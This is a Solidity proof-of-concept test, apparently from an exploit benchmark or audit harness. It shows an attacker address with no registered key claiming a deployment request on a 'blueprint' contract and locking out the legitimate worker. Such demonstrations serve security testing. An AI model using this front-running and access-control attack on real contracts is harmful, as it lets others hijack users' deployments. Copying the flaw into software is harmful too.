// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_149_L00_r1 is ExhibitHarness {
    address internal constant USER = address(0xBEEF);
    address internal constant LEGIT_WORKER = address(0xCAFE);
    address internal constant ATTACKER = address(0xBAD);

    string internal constant PROPOSAL = "eyJ0eXBlIjoiREEifQ==";
    string internal constant SERVER = "https://example.com";

    function _createReq(bytes32 pid) internal returns (bytes32 req) {
        vm.prank(USER);
        req = blueprint.createProjectIDAndDeploymentRequest(pid, PROPOSAL, SERVER);
    }

    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_front_run", 1);
        _attacker(ATTACKER);

        vm.prank(LEGIT_WORKER);
        blueprint.setWorkerPublicKey(hex"010203");

        bytes32 p1 = bytes32(uint256(0x1234));
        bytes32 p2 = bytes32(uint256(0x1235));
        bytes32 r1 = _createReq(p1);
        bytes32 r2 = _createReq(p2);

        vm.prank(LEGIT_WORKER);
        bool okBefore = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p1, r1)
        );
        assertTrue(okBefore, "legit worker could not claim before attack");

        vm.prank(ATTACKER);
        bool attackOk = blueprint.submitDeploymentRequest(p2, r2);
        assertTrue(attackOk, "attacker claim failed");

        (, address workerAfter) = blueprint.requestDeploymentStatus(r2);
        assertEq(workerAfter, ATTACKER, "attacker not assigned");

        vm.prank(LEGIT_WORKER);
        bool okAfter = _probe(
            "workerClaim",
            address(blueprint),
            abi.encodeWithSignature("submitDeploymentRequest(bytes32,bytes32)", p2, r2)
        );
        assertFalse(okAfter, "legit worker still able to claim after attack");
    }
}
